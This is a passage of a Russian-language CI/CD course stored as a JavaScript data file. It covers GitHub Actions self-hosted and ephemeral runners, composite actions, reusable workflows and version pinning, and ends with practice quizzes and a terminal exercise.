                    'Эфемерность важнее брандмауэра: общий раннер оставляет после job кэши, историю shell и иногда файлы с секретами предыдущего запуска.',
                    'ACTIONS_RUNNER_HOOKS позволяет выполнить скрипт до и после job — удобно для аудита, очистки workspace и проверки, что раннер не остался грязным.',
                    'Не давайте раннеру долгоживущие облачные ключи: для деплоя используйте OIDC с короткоживущим токеном и trust policy, привязанной к репозиторию и environment.',
                  ],
                },
                {
                  type: 'note',
                  text: 'Проверка на собеседовании: «Чем опасен self-hosted runner в публичном репозитории?» — тем, что любой форк приносит workflow, который выполнится на вашем сервере с доступом к внутренней сети, а не только к коду репозитория. Лечится не «доверенными контрибьюторами» в одиночку, а комбинацией: приватный репозиторий, обязательное ревью workflow-файлов, эфемерные раннеры и сетевые политики.',
                },
              ],
            },
            {
              id: 'cd-l10-s3',
              title: 'Ephemeral runners и autoscaling',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Один долгоживущий runner — это риск: если он скомпрометирован, злоумышленник получит данные всех job-ов. Решение — ephemeral (одноразовые) runners: каждый job запускается на чистой машине, которая удаляется после завершения. Так работают GitHub-hosted runners под капотом.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Actions Runner Controller (ARC) в Kubernetes',
                  code: '# Установка ARC в K8s-кластер\nhelm install arc --namespace arc-systems --create-namespace oci://ghcr.io/actions/actions-runner-controller-charts/gha-runner-scale-set-controller\n\n# Scale set: min 0, max 20 runners\nhelm install arc-runner-set --namespace arc-runners --create-namespace --set githubConfigUrl="https://github.com/myorg/myrepo" --set githubConfigSecret.github_token="$GITHUB_TOKEN" --set minRunners=0 --set maxRunners=20 oci://ghcr.io/actions/actions-runner-controller-charts/gha-runner-scale-set\n\n# В workflow:\n# runs-on: arc-runner-set',
                },
                {
                  type: 'list',
                  items: [
                    'ARC — оператор для K8s, запускает runners как Pod-ы',
                    'minRunners=0 — нет постоянных runners, экономим ресурсы',
                    'maxRunners=20 — лимит на пиковую нагрузку',
                    'Каждый job → отдельный Pod → удаляется после завершения',
                    'KEDA — автоскейлер на основе очереди job-ов в GitHub',
                  ],
                },
                { type: 'note', text: 'В 2025 стандарт для self-hosted на масштабе — ARC (Actions Runner Controller) в Kubernetes. Для маленьких команд — обычный runner на одном сервере.' },
                {
                  type: 'p',
                  text: 'Эфемерность — это модель угроз, а не оптимизация. Между job-ами на общем раннере остаются workspace, docker-слои, кэши пакетов, переменные окружения и иногда ключи; одноразовый раннер делает каждый job чистым листом и превращает компрометацию в ограниченный по времени инцидент. Официальный Actions Runner Controller (ARC) доводит идею до конца: контроллер в Kubernetes и scale set, который поднимает по Pod-у на job и удаляет его после завершения.',
                },
                {
                  type: 'table',
                  caption: 'Три модели раннеров',
                  head: ['Модель', 'Жизненный цикл', 'Кэш', 'Безопасность'],
                  rows: [
                    ['Hosted', 'VM на job, удаляется', 'кэш-сервис GitHub, 10 ГБ', 'высокая, изоляция на стороне GitHub'],
                    ['Persistent self-hosted', 'живёт месяцами', 'локальный диск, переживает job', 'низкая без гигиены: общий workspace'],
                    ['Ephemeral ARC', 'Pod на job', 'нет, нужен внешний кэш', 'высокая: чистое окружение каждый раз'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'values.yaml для gha-runner-scale-set: ноль простоя и лимит',
                  lang: 'yaml',
                  code: 'githubConfigUrl: https://github.com/myorg/myrepo\ngithubConfigSecret: github-token\nminRunners: 0          # платим только за job-ы\nmaxRunners: 20         # потолок на пик\n\ntemplate:\n  spec:\n    containers:\n      - name: runner\n        image: ghcr.io/actions/actions-runner:latest\n        resources:\n          requests: { cpu: "2", memory: "4Gi" }\n          limits:   { cpu: "4", memory: "8Gi" }\n    nodeSelector: { pool: ci }\n    tolerations:\n      - key: workload\n        operator: Equal\n        value: ci\n        effect: NoSchedule',
                },
                {
                  type: 'list',
                  items: [
                    'ARC — это контроллер + listener scale set + Pod на job; Pod удаляется после job, поэтому эфемерность включена по умолчанию.',
                    'minRunners=0 экономит деньги, но первый job платит за pull образа и старт Pod (30–90 секунд); для PR-пайплайна держите minRunners=1.',
                    'Кэш не переживает Pod: Docker-слои — в registry cache, pip/npm — в PVC или внешний cache-сервис, иначе каждая сборка с нуля.',
                    'maxRunners должен быть согласован с квотой кластера и лимитом одновременных job в GitHub, иначе задачи стоят в очереди GitHub, а не в Kubernetes.',
                    'Скейлинг официального ARC опирается на listener и очередь job-ов; KEDA-автоскейлинг — это community actions-runner-controller, другой проект, их часто путают.',
                    'Spot/preemptible узлы удешевляют пул в 3–5 раз, но job должен быть идемпотентным: прерывание Pod не должно ломать деплой.',
                  ],
                },
              ],
            },
            {
              id: 'cd-l10-s4',
              title: 'Проверь себя: безопасность',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Почему нельзя запускать self-hosted runner на публичном репозитории?',
                options: [
                  { id: 'a', text: 'GitHub запрещает' },
                  { id: 'b', text: 'Любой из fork может выполнить код на вашем сервере через PR' },
                  { id: 'c', text: 'Он не работает с public' },
                  { id: 'd', text: 'Слишком медленно' },
                ],
                correct: ['b'],
                explanation: 'Публичный репозиторий → любой может сделать fork и PR. Workflow из PR запустится на вашем runner. Атакующий получит код-выполнение на сервере и потенциально доступ к внутренней сети. Только private с доверенными контрибьюторами.',
              },
            },
            {
              id: 'cd-l10-s5',
              title: 'Проверь себя: ephemeral',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте концепцию и её роль',
                pairs: [
                  { left: 'Self-hosted runner', right: 'Свой сервер вместо hosted VPS GitHub' },
                  { left: 'Ephemeral runner', right: 'Одноразовый: создаётся на job, удаляется после' },
                  { left: 'ARC в Kubernetes', right: 'Оператор для автомасштабирования runners' },
                  { left: 'minRunners=0', right: 'Нет постоянных runners — экономим ресурсы' },
                ],
                explanation:
                  'Self-hosted — свой сервер. Ephemeral — одноразовый (безопаснее). ARC — оператор в K8s. minRunners=0 — «ноль до первого job-а». Комбинация: ARC + ephemeral + minRunners=0 даёт безопасный и дешёвый self-hosted.',
              },
            },
          ],
        },
        {
          id: 'cd-l11',
          title: 'Composite actions и reusable workflows',
          minutes: 30,
          steps: [
            {
              id: 'cd-l11-s1',
              title: 'Composite action — переиспользовать шаги',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Composite action — набор шагов, который можно переиспользовать внутри одного workflow или между workflow. Хранится в отдельном репозитории или в `.github/actions/<name>/action.yml`. Отличие от reusable workflow: composite — это про шаги, reusable — про целые job-ы.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: '.github/actions/setup-python-with-deps/action.yml',
                  code: 'name: Setup Python with deps\ndescription: Устанавливает Python и кэширует pip\n\ninputs:\n  python-version:\n    description: "Версия Python"\n    required: true\n    default: "3.12"\n  requirements-file:\n    description: "Файл с зависимостями"\n    default: "requirements.txt"\n\nruns:\n  using: composite\n  steps:\n    - uses: actions/setup-python@v5\n      with:\n        python-version: ${{ inputs.python-version }}\n        cache: pip\n    - run: pip install -r ${{ inputs.requirements-file }}\n      shell: bash',
                },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Использование composite action',
                  code: 'jobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: ./.github/actions/setup-python-with-deps\n        with:\n          python-version: "3.12"\n      - run: pytest',
                },
                {
                  type: 'p',
                  text: 'Composite action — это action.yml с runs.using: composite, который выполняется в текущем job, на текущем runner и в текущем workspace. Контракт простой: inputs (всегда строки, с required и default), outputs (маппинг на steps.<id>.outputs) и steps. Каждый run-шаг обязан явно указать shell — composite не наследует shell job-а. Контекст secrets внутри action.yml недоступен: секреты приходят только через env или inputs, поэтому action не может «сам достать» токен.',
                },
                {
                  type: 'code',
                  caption: '.github/actions/setup-python/action.yml — с inputs и output',
                  lang: 'yaml',
                  code: 'name: Setup Python\ndescription: Python + pip cache + dev-зависимости\n\ninputs:\n  python-version: { description: "Версия", required: false, default: "3.12" }\n  requirements:   { description: "Файл зависимостей", required: false, default: "requirements-dev.txt" }\n\noutputs:\n  python-path:\n    description: "Путь к интерпретатору"\n    value: ${{ steps.py.outputs.python-path }}\n\nruns:\n  using: composite\n  steps:\n    - id: py\n      uses: actions/setup-python@v5\n      with:\n        python-version: ${{ inputs.python-version }}\n        cache: pip\n        cache-dependency-path: ${{ inputs.requirements }}\n    - run: pip install -r "${{ inputs.requirements }}"\n      shell: bash\n    - run: echo "installed: $(python --version)"\n      shell: bash',
                },
                {
                  type: 'list',
                  items: [
                    'Локальный action ищется относительно workspace, поэтому actions/checkout должен стоять до uses: ./.github/actions/... .',
                    'github.action_path указывает на каталог самого action: скрипты запускайте как "${{ github.action_path }}/run.sh", иначе относительный путь будет от репозитория, а не от action.',
                    'Composite не поднимает отдельный runner: он делит с job env, workspace и уже выполненные шаги, поэтому «изолировать» им ничего нельзя.',
                    'Remote composite пиньте по SHA (uses: myorg/actions/setup-python@<sha>): тег @v1 — мутабельная ссылка, её можно переписать.',
                    'Кэш внутри composite — обычный actions/cache; ключ должен включать ОС и версию инструмента, иначе кэш переедет между несовместимыми версиями.',
                    'actionlint проверяет и composite, и workflows; добавьте его в CI, чтобы не ловить синтаксис только в момент вызова.',
                  ],
                },
                {
                  type: 'code',
                  caption: 'Вызов локального composite с использованием output',
                  lang: 'yaml',
                  code: 'jobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4          # без него локальный action не найден\n      - id: setup\n        uses: ./.github/actions/setup-python\n        with:\n          python-version: "3.12"\n      - run: pytest\n      - run: echo "python: ${{ steps.setup.outputs.python-path }}"',
                },
              ],
            },
            {
              id: 'cd-l11-s2',
              title: 'Reusable workflow — переиспользовать job',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: '.github/workflows/reusable-test.yml',
                  code: 'name: Reusable test\n\non:\n  workflow_call:\n    inputs:\n      python-version:\n        required: true\n        type: string\n    secrets:\n      CODECOV_TOKEN:\n        required: false\n\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-python@v5\n        with:\n          python-version: ${{ inputs.python-version }}\n          cache: pip\n      - run: pip install -r requirements-dev.txt\n      - run: pytest --cov=src\n      - uses: codecov/codecov-action@v4\n        if: ${{ secrets.CODECOV_TOKEN != "" }}\n        with:\n          token: ${{ secrets.CODECOV_TOKEN }}',
                },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: '.github/workflows/ci.yml — вызов reusable',
                  code: 'jobs:\n  test-311:\n    uses: ./.github/workflows/reusable-test.yml\n    with:\n      python-version: "3.11"\n    secrets:\n      CODECOV_TOKEN: ${{ secrets.CODECOV_TOKEN }}\n\n  test-312:\n    uses: ./.github/workflows/reusable-test.yml\n    with:\n      python-version: "3.12"\n    secrets:\n      CODECOV_TOKEN: ${{ secrets.CODECOV_TOKEN }}',
                },
                { type: 'note', text: 'Reusable workflow вызывается через `jobs.<name>.uses`. Composite action — через `steps[].uses`. Reusable — это целый job на отдельном runner, composite — это шаги внутри существующего job.' },
                {
                  type: 'p',
                  text: 'Reusable workflow — отдельный файл с on: workflow_call, который вызывается на уровне job. Он получает собственный runner и workspace, поэтому шаги вызывающего job к нему не примешиваются. Секреты не наследуются: либо secrets: inherit, либо явный список. Права GITHUB_TOKEN вызывающего можно только понизить — повысить их внутри called workflow нельзя. Вложенность ограничена четырьмя уровнями, а env вызывающего не передаётся: параметры идут через inputs.',
                },
                {
                  type: 'code',
                  caption: '.github/workflows/test.yml — reusable с inputs, secrets и output',
                  lang: 'yaml',
                  code: 'on:\n  workflow_call:\n    inputs:\n      python-version: { type: string, required: true }\n      coverage:       { type: boolean, default: false }\n    secrets:\n      CODECOV_TOKEN: { required: false }\n    outputs:\n      coverage-total:\n        description: "Итоговое покрытие"\n        value: ${{ jobs.test.outputs.coverage }}\n\npermissions:\n  contents: read\n\njobs:\n  test:\n    runs-on: ubuntu-latest\n    outputs:\n      coverage: ${{ steps.pytest.outputs.total }}\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-python@v5\n        with:\n          python-version: ${{ inputs.python-version }}\n          cache: pip\n      - id: pytest\n        run: |\n          pytest --cov=src --cov-report=term | tee cov.txt\n          echo "total=$(grep TOTAL cov.txt | awk \'{print $4}\')" >> "$GITHUB_OUTPUT"\n      - if: ${{ inputs.coverage }}\n        uses: codecov/codecov-action@v4\n        with:\n          token: ${{ secrets.CODECOV_TOKEN }}',
                },
                {
                  type: 'code',
                  caption: 'Вызов: матрица по версиям Python на уровне job',
                  lang: 'yaml',
                  code: 'jobs:\n  test:\n    strategy:\n      matrix:\n        python: ["3.11", "3.12"]\n    uses: ./.github/workflows/test.yml\n    with:\n      python-version: ${{ matrix.python }}\n      coverage: true\n    secrets:\n      CODECOV_TOKEN: ${{ secrets.CODECOV_TOKEN }}\n  deploy:\n    needs: test\n    uses: myorg/.github/.github/workflows/deploy.yml@v1\n    secrets: inherit',
                },
                {
                  type: 'list',
                  items: [
                    'В job с uses нельзя добавить steps, runs-on или environment — только with, secrets, strategy, permissions, concurrency, needs и if.',
                    'secrets: inherit удобен, но отдаёт все секреты, включая ненужные; явный список ограничивает радиус поражения.',
                    'Если called workflow просит больше прав, чем дал вызывающий, job упадёт, а не повысит права: permissions определяются на уровне вызывающего.',
                    'concurrency внутри called workflow действует на его job-ы; чтобы сериализовать деплой между вызовами, задавайте группу на уровне вызывающего job.',
                    'Для межрепозиторного вызова репозиторий должен быть доступен вызывающему (public или private с настройкой доступа), а ссылка — @v1 или SHA.',
                    'outputs reusable workflow маппятся из outputs job-а, а не из шагов: сначала положите значение в steps.<id>.outputs, затем в job.outputs.',
                  ],
                },
              ],
            },
            {
              id: 'cd-l11-s3',
              title: 'Что выбрать',
              type: 'theory',
              blocks: [
                {
                  type: 'table',
                  caption: 'Composite vs Reusable',
                  head: ['Критерий', 'Composite action', 'Reusable workflow'],
                  rows: [
                    ['Единица', 'Шаги внутри одного job', 'Целый job (на своём runner)'],
                    ['Вызов', '`steps[].uses: ./.github/actions/x`', '`jobs.<name>.uses: ./.github/workflows/x.yml`'],
                    ['Секреты', 'Наследуются из job автоматически', 'Передаются явно через `secrets:`'],
                    ['Изоляция', 'Работает в том же runner', 'Свой runner, свой workspace'],
                    ['Когда', 'Повторяющиеся шаги (setup, login, install)', 'Повторяющиеся job-ы (test, deploy)'],
                  ],
                },
                { type: 'note', text: 'На собеседовании: «Как переиспользовать логику CI между репозиториями?» — Reusable workflow в отдельном репозитории (`.github` репозиторий организации). Все репозитории вызывают его через `owner/repo/.github/workflows/x.yml@v1`.' },
                {
                  type: 'table',
                  caption: 'Решение о форме переиспользования',
                  head: ['Критерий', 'Composite action', 'Reusable workflow'],
                  rows: [
                    ['Граница', 'шаги внутри job', 'job целиком на своём runner'],
                    ['Runner и workspace', 'общие с job', 'свои'],
                    ['Секреты', 'через env/inputs, secrets-контекст недоступен', 'явно или secrets: inherit'],
                    ['Права GITHUB_TOKEN', 'наследуются от job', 'только понижение'],
                    ['Матрица', 'внутри шагов вызывающего job', 'strategy на job с uses'],
                    ['Деплой и environment', 'нельзя навесить environment на набор шагов', 'environment задаётся на вызывающем job'],
                    ['Когда', 'setup, login, install, повторяющиеся шаги', 'тесты, сборка, деплой — повторяющиеся job-ы'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Общий workflow — это зависимость, и к ней применимы те же правила, что к пакету: @v1 может измениться без вашего коммита. Для организационного .github-репозитория заведите релизы (тег + changelog), CODEOWNERS на .github/workflows/, защиту тегов и Dependabot для uses-ссылок. В критичных репозиториях пиньте SHA и обновляйте его осознанно: mutable-тег экономит минуты, но превращает чужой коммит в ваш инцидент. Это часть supply chain: SBOM и подписи образа не спасут, если пайплайн выполняет чужой код из mutable-ссылки.',
                },
                {
                  type: 'code',
                  caption: 'Пиннинг общей зависимости: SHA в вызове + автоматическое обновление',
                  lang: 'yaml',
                  code: '# .github/workflows/ci.yml\njobs:\n  test:\n    # тег @v1 мог переехать; SHA фиксирует конкретный коммит\n    uses: myorg/.github/.github/workflows/test.yml@8f3c1a2d4e5f60718293a4b5c6d7e8f901234567\n    with:\n      python-version: "3.12"\n\n# .github/dependabot.yml — обновления приходят PR-ом, а не молча\nversion: 2\nupdates:\n  - package-ecosystem: github-actions\n    directory: /\n    schedule: { interval: weekly }\n    groups:\n      actions: { patterns: ["*"] }',
                },
                {
                  type: 'note',
                  text: 'Не абстрагируйте раньше времени: два похожих job-а дешевле держать рядом, чем поддерживать общий workflow с десятком флагов. Общий слой оправдан, когда различий меньше, чем параметров. И помните про ограничение: composite не может вызвать reusable workflow — reusable вызывается только на уровне job, поэтому «сложить» всю логику в один composite не получится.',
                },
              ],
            },
            {
              id: 'cd-l11-s4',
              title: 'Проверь себя: composite vs reusable',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Чем reusable workflow отличается от composite action?',
                options: [
                  { id: 'a', text: 'Ничем' },
                  { id: 'b', text: 'Composite — это шаги внутри job, reusable — целый job на отдельном runner' },
                  { id: 'c', text: 'Composite быстрее' },
                  { id: 'd', text: 'Reusable не поддерживает secrets' },
                ],
                correct: ['b'],
                explanation: 'Composite action = «функция из шагов», работает в текущем job. Reusable workflow = «функция из job-ов», запускается на своём runner, требует явной передачи secrets.',
              },
            },
            {
              id: 'cd-l11-s5',
              title: 'Проверь себя: между репозиториями',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Как переиспользовать workflow между разными репозиториями организации?',
                options: [
                  { id: 'a', text: 'Скопировать YAML во все репозитории' },
                  { id: 'b', text: 'Reusable workflow в `.github`-репозитории организации: `owner/repo/.github/workflows/x.yml@v1`' },
                  { id: 'c', text: 'Только через composite actions' },
                  { id: 'd', text: 'Это невозможно' },
                ],
                correct: ['b'],
                explanation:
                  'Стандарт — `.github`-репозиторий организации (например, `myorg/.github`). Все репозитории вызывают `uses: myorg/.github/.github/workflows/ci.yml@v1`. Обновление workflow — в одном месте, все репозитории получают его. Версия — через `@v1` (тег). Composite actions между репозиториями тоже можно, но reusable workflow — стандарт для job-ов.',
              },
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m4 — Практикум (было cd-m3)
    // ─────────────────────────────────────────────
    {
      id: 'cd-b-m4',
      title: 'Практикум',
      lessons: [
        {
          id: 'cd-l8',
          title: 'Практика: пайплайны и деплой',
          minutes: 35,
          steps: [
            {
              id: 'cd-l8-s1',
              title: 'Delivery vs Deployment',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Чем Continuous Delivery отличается от Continuous Deployment?',
                options: [
                  { id: 'a', text: 'Delivery — деплой по кнопке, Deployment — автоматически' },
                  { id: 'b', text: 'Delivery — для Docker, Deployment — для серверов' },
                  { id: 'c', text: 'Ничем' },
                  { id: 'd', text: 'Delivery — это CI' },
                ],
                correct: ['a'],
                explanation: 'Delivery — всё готово, но деплой в прод требует ручного approve. Deployment — автоматом в прод, если тесты прошли.',
              },
            },
            {
              id: 'cd-l8-s2',
              title: 'Стадии pipeline',
              type: 'quiz',
              quiz: {
                kind: 'sorting',
                question: 'Расставьте стадии CI/CD в правильном порядке (от самого быстрого к самому долгому)',
                items: ['Lint', 'Unit-тесты', 'Build (Docker)', 'E2E-тесты', 'Deploy'],
                correct: ['Lint', 'Unit-тесты', 'Build (Docker)', 'E2E-тесты', 'Deploy'],
                explanation: 'Сначала быстрые проверки (lint, unit), потом сборка, потом долгие E2E, и только потом деплой.',
              },
            },
            {
              id: 'cd-l8-s3',
              title: 'Триггер и базовый job в GitHub Actions',
              type: 'quiz',
              quiz: {
                kind: 'cloze',
                question: 'Заполните ключевые секции YAML для запуска workflow на `push` и `pull_request` на раннере `ubuntu-latest`:',
                text: 'name: CI\n____: [push, pull_request]\njobs:\n  test:\n    ____: ubuntu-latest',
                blanks: [
                  { accepted: ['on'], hint: 'ключ триггера событий' },
                  { accepted: ['runs-on'], hint: 'выбор ОС раннера' },
                ],
                explanation: 'Ключ on: задаёт события запуска workflow, а runs-on: определяет тип виртуальной машины (ubuntu-latest).',
              },
            },
            {
              id: 'cd-l8-s4',
              title: 'Секреты',
              type: 'quiz',
              quiz: {
                kind: 'fill',
                question: 'Как обратиться к секрету `DB_PASSWORD` в GitHub Actions?',
                accepted: ['${{ secrets.DB_PASSWORD }}', '${{secrets.DB_PASSWORD}}'],
                placeholder: '${{ ... }}',
                hint: 'secrets и имя',
                explanation: '${{ secrets.DB_PASSWORD }} — стандартный синтаксис. Значение будет замаскировано в логах.',
              },
            },
            {
              id: 'cd-l8-s5',
              title: 'Стратегии деплоя',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте стратегию деплоя и её суть',
                pairs: [
                  { left: 'Blue-Green', right: 'Два окружения, переключение трафика' },
                  { left: 'Canary', right: '5% → 25% → 100% трафика' },
                  { left: 'Rolling', right: 'Постепенная замена подов' },
                  { left: 'Feature flag', right: 'Включение фичи в рантайме' },
                ],
                explanation: 'Blue-Green — два окружения. Canary — постепенная раскатка. Rolling — стандарт K8s. Feature flag — деплой ≠ релиз.',
              },
            },
            {
              id: 'cd-l8-s6',
              title: 'Время PR-пайплайна',
              type: 'quiz',
              quiz: {
                kind: 'number',
                question: 'Какое максимальное время выполнения CI на PR считается комфортным (в минутах)?',
                correct: 15,
                explanation: 'Оптимум — 10–15 минут. Если дольше, разработчики перестают ждать и мержат вслепую.',
              },
            },
            {
              id: 'cd-l8-s7',
              title: 'Что блокирует merge',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что стоит делать обязательной проверкой (required check) в PR?',
                options: [
                  { id: 'a', text: 'Lint' },
                  { id: 'b', text: 'Unit-тесты' },
                  { id: 'c', text: 'Полный нагрузочный тест (30 минут)' },
                  { id: 'd', text: 'Smoke E2E (5 минут)' },
                ],
                correct: ['a', 'b', 'd'],
                explanation: 'Lint, unit, smoke E2E — быстрые проверки. Полный нагрузочный тест — только ночью, он не должен блокировать PR.',
              },
            },
            {
              id: 'cd-l8-s8',
              title: 'Кэш vs артефакт',
              type: 'quiz',
              quiz: {
                kind: 'table',
                question: 'Отметьте, что верно для каждого механизма',
                columns: ['Кэш', 'Артефакт'],
                rows: [
                  { label: 'Ускоряет повторные запуски', correct: ['Кэш'] },
                  { label: 'Передаёт файлы между job-ами', correct: ['Артефакт'] },
                  { label: 'Содержит, например, node_modules', correct: ['Кэш'] },
                  { label: 'Содержит собранный jar/Docker-образ', correct: ['Артефакт'] },
                ],
                explanation: 'Кэш — ускоряет (pip, npm). Артефакт — результат сборки, передаётся между job.',
              },
            },
            {
              id: 'cd-l8-s9',
              title: 'Шаг в GitHub Actions',
              type: 'quiz',
              quiz: {
                kind: 'code',
                question: 'Напишите шаг (step) в GitHub Actions, который запускает команду `pytest -v`.',
                starterCode: '- name: Run tests\n  ',
                mustInclude: [
                  { pattern: 'run:\\s*pytest -v', message: 'Нужен ключ run с командой pytest -v' },
                ],
                explanation: '- name: Run tests\n  run: pytest -v',
              },
            },
            {
              id: 'cd-l8-s10',
              title: 'Docker в CI',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Зачем на PR обычно ставят `push: false` при сборке Docker-образа?',
                options: [
                  { id: 'a', text: 'Docker не работает на PR' },
                  { id: 'b', text: 'Чтобы проверить сборку, но не засорять registry и не ломать latest' },
                  { id: 'c', text: 'Это ускоряет сборку в 10 раз' },
                  { id: 'd', text: 'Чтобы не платить за Docker Hub' },
                ],
                correct: ['b'],
                explanation: 'На PR достаточно проверить, что Dockerfile собирается. Push в registry — только для main и тегов.',
              },
            },
            {
              id: 'cd-l8-s11',
              title: 'Тренажёр: multi-arch сборка с buildx и запуск workflow',
              type: 'theory',
              blocks: [
                {
                  type: 'terminal',
                  terminal: {
                    prompt: 'ci@runner:~/repo$',
                    task: 'Прогоните линтер ruff check ., соберите multi-arch образ ghcr.io/myorg/app:1.0 под linux/amd64,linux/arm64 через docker buildx build --push и запустите workflow deploy.yml утилитой GitHub CLI (gh workflow run).',
                    commands: [
                      {
                        instruction: 'Шаг 1: Запустите проверку кода линтером ruff в текущей директории (ruff check .)',
                        acceptedPatterns: ['^ruff\\s+check\\s+\\.$'],
                        output: 'All checks passed!',
                      },
                      {
                        instruction: 'Шаг 2: Соберите и запушьте multi-arch образ ghcr.io/myorg/app:1.0 для платформ linux/amd64,linux/arm64',
                        acceptedPatterns: [
                          '^docker\\s+buildx\\s+build\\s+(?=.*--platform\\s+linux/amd64,linux/arm64)(?=.*-t\\s+ghcr\\.io/myorg/app:1\\.0)(?=.*--push).*\\.$',
                        ],
                        output: '[+] Building 6.1s (14/14) FINISHED\n => exporting to image\n => pushing manifest for ghcr.io/myorg/app:1.0',
                      },
                      {
                        instruction: 'Шаг 3: Запустите workflow deploy.yml с помощью GitHub CLI (gh workflow run deploy.yml)',
                        acceptedPatterns: ['^gh\\s+workflow\\s+run\\s+deploy\\.ya?ml$'],
                        output: '✓ Created workflow_dispatch event for deploy.yml at main',
                      },
                    ],
                    solution: 'ruff check .\ndocker buildx build --platform linux/amd64,linux/arm64 -t ghcr.io/myorg/app:1.0 --push .\ngh workflow run deploy.yml',
                    hint: 'Используйте ruff check ., затем docker buildx build --platform linux/amd64,linux/arm64 -t ghcr.io/myorg/app:1.0 --push . и gh workflow run deploy.yml.',
                  },
                },
                {
                  type: 'p',
                  text: 'Разбор тренажёра: три команды — это три стадии реального пайплайна, выстроенные по цене. ruff check . работает секунды и ловит синтаксис, неиспользуемые импорты и часть багов до того, как запустится что-то дорогое. docker buildx build --platform linux/amd64,linux/arm64 --push собирает два образа и публикует индекс; флаг --push здесь не украшение: мультиплатформенный результат нельзя загрузить в локальный Docker, он существует только в registry. gh workflow run deploy.yml запускает workflow с триггером workflow_dispatch — это ручной шлюз для повторного деплоя, а не замена CI.',
                },
                {
                  type: 'code',
                  caption: 'Проверка результата после тренажёра',
                  lang: 'bash',
                  code: '# 1. В индексе действительно две платформы и один digest\ndocker buildx imagetools inspect ghcr.io/myorg/app:1.0\n\n# 2. Запуск виден в очереди и завершился успешно\ngh run list --workflow=deploy.yml --limit 5\ngh run watch "$(gh run list --workflow=deploy.yml --limit 1 --json databaseId --jq \'.[0].databaseId\')"\n\n# 3. Если job упал — только логи упавших шагов\ngh run view --log-failed\n\n# 4. Локальная проверка конкретной платформы (индекс сам не запустится)\ndocker pull --platform linux/amd64 ghcr.io/myorg/app:1.0\ndocker run --rm --platform linux/amd64 ghcr.io/myorg/app:1.0 --version',
                },
                {
                  type: 'note',
                  text: 'В продакшене эти же команды живут в YAML, а не в терминале: линт и unit-тесты — на pull_request, buildx --push — только на main или тег, gh workflow run — для ручного повторного деплоя после инцидента. К этому добавляются пиннинг Actions по SHA, кэш слоёв и бюджет 10–15 минут на PR-пайплайн. DORA-метрики (lead time, change failure rate, time to restore) считаются по таким запускам, поэтому история workflow — это не логи, а источник метрик.',
                },
              ],
            },
          ],
        },
      ],
    },
  ],
};